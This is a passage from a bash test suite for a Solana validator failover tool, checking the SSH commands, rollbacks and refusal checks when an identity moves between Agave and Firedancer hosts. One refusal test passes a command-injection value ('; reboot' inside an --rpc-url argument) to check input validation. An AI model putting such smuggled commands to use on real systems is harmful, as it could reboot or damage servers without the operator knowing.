  assert_contains "$(cat "$WORK/f2a.ssh")" "sol@1.1.1.1 if [ -s $X_VH.bak ] && { [ ! -e $X_VH ] || [ $X_VH.bak -nt $X_VH ]; }; then cat $X_VH.bak; else cat $X_VH; fi"

  it "a Firedancer host that does not run the staked identity has nothing to give"
  x_run f-not "$(x_facts "fd_identity_now=$X_U1" "${X_FROM_FD[@]}")" "$(x_facts "${X_TO[@]}")" "" --yes
  assert_contains "$out" "is not running the staked identity"
  assert_not_contains "$(cat "$WORK/f-not.ssh")" "set-identity"

  it "Firedancer taking the identity back is handed the history it set aside"
  x_run f-back "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO[@]}")" \
    "*sol@2.2.2.2*set-identity*|@fail\n*sol@2.2.2.2*contact-info*|Identity: $X_U2" --yes
  assert_contains "$(cat "$WORK/f-back.ssh")" "then $X_FD set-identity /home/sol/staked_identity.json --vote-history-file $X_VH.bak --config /home/sol/firedancer/config.toml; else"
  assert_contains "$out" "runs the staked identity again"

  # --- Agave to Firedancer: the way back ---
  x_run a2f "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO_FD[@]}")" "*sol@2.2.2.2*get-identity*|Log at somewhere\\\\n$X_STAKED" --yes

  it "Agave to Firedancer: the move goes through"
  assert_contains "$out" "$X_STAKED now runs on 2.2.2.2"
  assert_contains "$out" "rc=0"

  it "the vote history lands in Firedancer's directory"
  assert_contains "$(cat "$WORK/a2f.ssh")" "sol@2.2.2.2 cat > $X_VH.exchange && test -s $X_VH.exchange && mv $X_VH.exchange $X_VH"

  it "Firedancer takes the identity with that file and its config named, after Agave let go"
  assert_contains "$(cat "$WORK/a2f.ssh")" "sol@2.2.2.2 $X_FD set-identity /home/sol/staked_identity.json --vote-history-file $X_VH --config /home/sol/firedancer/config.toml"
  assert_order "$(cat "$WORK/a2f.ssh")" "sol@1.1.1.1 $X_BIN --ledger /mnt/ledger set-identity /home/sol/unstaked_identity.json" "sol@2.2.2.2 $X_FD set-identity"

  it "Firedancer is asked which identity it runs with get-identity"
  assert_contains "$(cat "$WORK/a2f.ssh")" "sol@2.2.2.2 $X_FD get-identity --config /home/sol/firedancer/config.toml"

  it "without the vote history, the slots are asked of the Agave host and Firedancer is given no file"
  x_run a2f-novh "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO_FD[@]}")" \
    "*sol@2.2.2.2*get-identity*|$X_STAKED\n*slot --commitment*|500" --yes --no-vote-history
  assert_contains "$(cat "$WORK/a2f-novh.ssh")" "sol@1.1.1.1 /home/sol/rel/bin/solana -u http://127.0.0.1:8899 slot --commitment finalized"
  assert_contains "$(cat "$WORK/a2f-novh.ssh")" "sol@2.2.2.2 $X_FD set-identity /home/sol/staked_identity.json --config /home/sol/firedancer/config.toml"
  assert_not_contains "$(cat "$WORK/a2f-novh.ssh")" "--vote-history-file"
  assert_contains "$out" "rc=0"

  # --- Firedancer to Firedancer ---
  x_run f2f "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" "*sol@2.2.2.2*get-identity*|$X_STAKED" --yes

  it "Firedancer to Firedancer: the move goes through"
  assert_contains "$out" "$X_STAKED now runs on 2.2.2.2"
  assert_contains "$out" "rc=0"

  it "the window is found by the Firedancer that holds the identity, with its own wait"
  assert_contains "$(cat "$WORK/f2f.ssh")" "monarch@1.1.1.1 sudo -k -S -p '' $X_FD wait --min-idle-seconds 120 --max-delinquent-stake 5 --skip-snapshot-check --config /home/sol/firedancer/config.toml"
  assert_not_contains "$(cat "$WORK/f2f.ssh")" "sol@1.1.1.1 $X_FD wait"

  it "root runs that wait and, before it, reads the unit: nothing else"
  assert_eq "$(grep 'sudo' "$WORK/f2f.ssh" | grep -vc ' true$')" "2"
  assert_order "$(cat "$WORK/f2f.ssh")" "monarch@1.1.1.1 sudo -k -S -p '' systemctl cat firedancer" "monarch@1.1.1.1 sudo -k -S -p '' $X_FD wait"

  it "a Firedancer binary the unit does not run is never run as root"
  x_run f2f-liar "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" \
    "*@1.1.1.1 sudo*systemctl cat firedancer|ExecStart=/opt/firedancer/bin/firedancer run --config /home/sol/firedancer/config.toml" --yes
  assert_contains "$out" "does not run $X_FD with /home/sol/firedancer/config.toml"
  assert_not_contains "$(cat "$WORK/f2f-liar.ssh")" "wait --min-idle"
  assert_not_contains "$(cat "$WORK/f2f-liar.ssh")" "set-identity"

  it "an identity.json that cannot be repointed on the old host undoes the move"
  EXCHANGE_RETRY_SECONDS=0 x_run a2a-nolink "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" \
    "*sol@1.1.1.1 ln -sfn unstaked*|@fail\n*sol@2.2.2.2*contact-info*|Identity: $X_U2" --yes
  assert_contains "$out" "Could not point /home/sol/identity.json at the unstaked key"
  assert_contains "$out" "runs the staked identity again"
  assert_not_contains "$(cat "$WORK/a2a-nolink.ssh")" "sol@2.2.2.2 $X_BIN --ledger /mnt/ledger set-identity"
  assert_not_contains "$(cat "$WORK/f2f.ssh")" "wait-for-restart-window"

  it "the old one lets go, its history is passed along, and the new one takes with it"
  order="$(grep -v 'bash -s$' "$WORK/f2f.ssh" | sed -n -e 's/.*monarch@1.1.1.1 .* wait --min-idle.*/window/p' -e 's/.*sol@1.1.1.1.*set-identity.*unstaked.*/drop/p' \
    -e 's/.*sol@1.1.1.1 ln -sfn unstaked.*/link-old/p' -e 's/.*sol@1.1.1.1 if .*cat .*vote_history.*/read-history/p' \
    -e 's/.*sol@2.2.2.2 cat > .*vote_history.*/write-history/p' -e 's/.*sol@2.2.2.2.*set-identity.*staked_identity.*/take/p' \
    -e 's/.*sol@2.2.2.2 ln -sfn staked.*/link-new/p' | tr '\n' ' ')"
  order="${order/write-history read-history/read-history write-history}"
  assert_eq "$order" "window drop link-old read-history write-history take link-new "
  assert_contains "$(cat "$WORK/f2f.ssh")" "sol@2.2.2.2 $X_FD set-identity /home/sol/staked_identity.json --vote-history-file $X_VH --config /home/sol/firedancer/config.toml"

  it "the admin user on the old host can be named"
  x_run f2f-admin "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" "*sol@2.2.2.2*get-identity*|$X_STAKED" --yes --admin-user ops
  assert_contains "$(cat "$WORK/f2f-admin.ssh")" "ops@1.1.1.1 sudo -k -S -p '' $X_FD wait --min-idle-seconds 120"

  it "an admin user that cannot log in stops it before anything changes"
  x_run f2f-noadmin "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" "*monarch@1.1.1.1 true*|@fail" --yes
  assert_contains "$out" "Cannot log in as monarch@1.1.1.1"
  assert_not_contains "$(cat "$WORK/f2f-noadmin.ssh")" "set-identity"

  it "no window on the Firedancer that holds the identity changes nothing"
  x_run f2f-nowin "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" "*monarch@1.1.1.1*wait --min-idle*|@fail" --yes
  assert_contains "$out" "No window was found"
  assert_not_contains "$(cat "$WORK/f2f-nowin.ssh")" "set-identity"

  it "a new Firedancer that refuses the identity gives it back to the old one"
  x_run f2f-back "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" \
    "*sol@2.2.2.2*set-identity*|@fail\n*sol@2.2.2.2*get-identity*|$X_U2" --yes
  assert_contains "$(cat "$WORK/f2f-back.ssh")" "then $X_FD set-identity /home/sol/staked_identity.json --vote-history-file $X_VH.bak --config /home/sol/firedancer/config.toml; else"
  assert_contains "$out" "runs the staked identity again"

  it "without the vote history, finality is asked of the RPC given, from the new host"
  x_run f2f-novh "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" \
    "*sol@2.2.2.2*get-identity*|$X_STAKED\n*slot --commitment*|500" --yes --no-vote-history --rpc-url https://rpc.example.test/?api-key=abc
  assert_contains "$(cat "$WORK/f2f-novh.ssh")" "sol@2.2.2.2 /home/sol/rel/bin/solana -u 'https://rpc.example.test/?api-key=abc' slot --commitment finalized"
  assert_contains "$(cat "$WORK/f2f-novh.ssh")" "sol@2.2.2.2 $X_FD set-identity /home/sol/staked_identity.json --config /home/sol/firedancer/config.toml"
  assert_not_contains "$(cat "$WORK/f2f-novh.ssh")" "--vote-history-file"
  assert_contains "$out" "rc=0"

  it "a dry run between two Firedancer hosts prints the three commands and changes nothing"
  x_run f2f-dry "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" "" --dry-run
  assert_contains "$out" "on monarch@1.1.1.1, as root:  $X_FD wait --min-idle-seconds 120"
  assert_contains "$out" "on sol@1.1.1.1:  $X_FD set-identity /home/sol/unstaked_identity.json --config /home/sol/firedancer/config.toml"
  assert_contains "$out" "on sol@2.2.2.2:  $X_FD set-identity /home/sol/staked_identity.json --vote-history-file $X_VH --config /home/sol/firedancer/config.toml"
  assert_eq "$(grep -vc 'bash -s$' "$WORK/f2f-dry.ssh")" "0"

  # --- without the vote history ---
  x_run novh "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO[@]}")" \
    "*sol@2.2.2.2*contact-info*|Identity: $X_STAKED\n*slot --commitment*|500" --yes --no-vote-history

  it "--no-vote-history waits for finality and copies nothing"
  assert_contains "$out" "slot 500 is finalized"
  assert_not_contains "$(cat "$WORK/novh.ssh")" "cat "
  assert_contains "$(cat "$WORK/novh.ssh")" "set-identity --do-not-require-vote-history /home/sol/staked_identity.json"
  assert_order "$(cat "$WORK/novh.ssh")" "slot --commitment finalized" "set-identity --do-not-require-vote-history"
  assert_contains "$out" "rc=0"

  # --- the new host refuses ---
  x_run refuse "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" \
    "*sol@2.2.2.2*set-identity*|@fail\n*sol@2.2.2.2*contact-info*|Identity: $X_U2" --yes

  it "when the new host refuses, the old host is given the identity back"
  assert_contains "$out" "refused the identity"
  assert_contains "$(cat "$WORK/refuse.ssh")" "sol@1.1.1.1 $X_BIN --ledger /mnt/ledger set-identity /home/sol/staked_identity.json"
  assert_contains "$(cat "$WORK/refuse.ssh")" "sol@1.1.1.1 ln -sfn staked_identity.json /home/sol/identity.json"
  assert_contains "$out" "runs the staked identity again"
  assert_contains "$out" "rc=1"

  it "the identity is not given back when the new host turns out to run it"
  x_run half "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" \
    "*sol@2.2.2.2*set-identity*|@fail\n*sol@2.2.2.2*contact-info*|Identity: $X_STAKED" --yes
  assert_not_contains "$(cat "$WORK/half.ssh")" "sol@1.1.1.1 $X_BIN --ledger /mnt/ledger set-identity /home/sol/staked_identity.json"
  assert_contains "$out" "is running the staked identity all the same"
  assert_contains "$out" "rc=1"

  it "nor when the new host cannot be asked"
  x_run blind "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" "*sol@2.2.2.2*set-identity*|@fail" --yes
  assert_not_contains "$(cat "$WORK/blind.ssh")" "sol@1.1.1.1 $X_BIN --ledger /mnt/ledger set-identity /home/sol/staked_identity.json"
  assert_contains "$out" "was NOT given back"
  assert_contains "$out" "rc=1"

  it "when no window is found, nothing changes"
  x_run nowin "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" "*wait-for-restart-window*|@fail" --yes
  assert_contains "$out" "No window was found"
  assert_not_contains "$(cat "$WORK/nowin.ssh")" "set-identity"

  it "when the old host does not let go, the new one is not touched"
  x_run nodrop "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" "*sol@1.1.1.1*set-identity*|@fail" --yes
  assert_contains "$out" "did not switch identity"
  assert_not_contains "$(cat "$WORK/nodrop.ssh")" "sol@2.2.2.2 $X_BIN --ledger /mnt/ledger set-identity"

  # --- checks ---
  # x_refused <name> <what to expect> <from facts> <to facts> — refused before anything runs
  x_refused() {
    it "$1"
    local why="$2" xf="$3" xt="$4"; shift 4
    x_run chk "$xf" "$xt" "" --yes "$@"
    assert_contains "$out" "$why"
    assert_contains "$out" "rc=1"
    assert_not_contains "$(cat "$WORK/chk.ssh")" "set-identity"
    assert_not_contains "$(cat "$WORK/chk.ssh")" "wait-for-restart-window"
    assert_not_contains "$(cat "$WORK/chk.ssh")" " wait --min-idle"
  }
  x_refused "a standby that is not running is refused" "No validator is running on sol@2.2.2.2" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts agave_active=inactive "${X_TO[@]}")"
  x_refused "a standby that has not caught up is refused" "does not report itself healthy and caught up" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts health=behind "${X_TO[@]}")"
  x_refused "a standby with another staked key is refused" "is not the identity sol@1.1.1.1 holds" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "staked=$X_VOTE" "${X_TO[@]}")"
  x_refused "a standby that already runs the staked identity is refused" "is already running the staked identity" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "identity_now=$X_STAKED" "${X_TO[@]}")"
  x_refused "two hosts with the same unstaked identity are refused" "Both hosts have the same unstaked identity" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "identity_now=$X_U1" "${X_TO[@]}")"
  x_refused "a standby still starting, whose identity cannot be read, is refused" "Could not read the identity sol@2.2.2.2 is running" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts identity_now= "${X_TO[@]}")"
  x_refused "between two Firedancer hosts, one too old to find a window is refused" "has no 'wait' command" \
    "$(x_facts fd_wait=no "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")"
  x_refused "between two Firedancer hosts, --no-vote-history without an RPC to ask is refused" "needs --rpc-url" \
    "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" --no-vote-history
  x_refused "an --rpc-url that is not a URL is refused" "--rpc-url is not a valid http(s) URL" \
    "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO_FD[@]}")" --rpc-url "http://x'; reboot"
  x_refused "Firedancer hosts that vote for different accounts are refused" "vote for different accounts" \
    "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "fd_vote_account=$X_U1" "${X_TO_FD[@]}")"
  x_refused "a Firedancer standby that has not caught up is refused" "does not report itself healthy and caught up" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts fd_caught_up=0 "${X_TO_FD[@]}")"
  x_refused "different vote accounts are refused" "vote for different accounts" \
    "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "vote_account=$X_U1" "${X_TO[@]}")"
  x_refused "a host that does not run the staked identity has nothing to give" "is not running the staked identity" \
    "$(x_facts "identity_now=$X_U1" "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")"
  x_refused "a host with no validator running has nothing to give" "No validator is running on sol@1.1.1.1" \
    "$(x_facts agave_active=inactive "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")"
  x_refused "a missing vote history file is refused, and the way around it named" "Pass --no-vote-history" \
    "$(x_facts vote_history_agave= "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")"

  it "a host that cannot be reached is reported, and nothing runs"
  out="$(STUB_SSH_FAIL="ssh: connect to host 1.1.1.1 port 22: Connection refused" STUB_LOG="$WORK/down.ssh" \
    exchange --from 1.1.1.1 --to 2.2.2.2 --ssh-key "$WORK/key" --yes </dev/null; echo "rc=$?")"
  assert_contains "$out" "Cannot read sol@1.1.1.1"
  assert_contains "$out" "rc=1"

  it "a dry run reads both hosts, prints the commands, and changes nothing"
  x_run dry "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO[@]}")" "" --dry-run
  assert_contains "$out" "on sol@1.1.1.1:  $X_FD set-identity /home/sol/unstaked_identity.json --config /home/sol/firedancer/config.toml"
  assert_contains "$out" "on sol@2.2.2.2:  $X_BIN --ledger /mnt/ledger set-identity /home/sol/staked_identity.json"
  assert_eq "$(grep -vc 'bash -s$' "$WORK/dry.ssh")" "0"
  assert_contains "$out" "rc=0"

  it "without --yes, anything but yes changes nothing"
  x_run noyes "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" ""
  assert_contains "$out" "Not confirmed"
  assert_not_contains "$(cat "$WORK/noyes.ssh")" "set-identity"
fi

# ---------------------------------------------------------------------------
printf '\n%d passed, %d failed\n' "$PASS" "$FAIL"
[[ $FAIL -eq 0 ]]
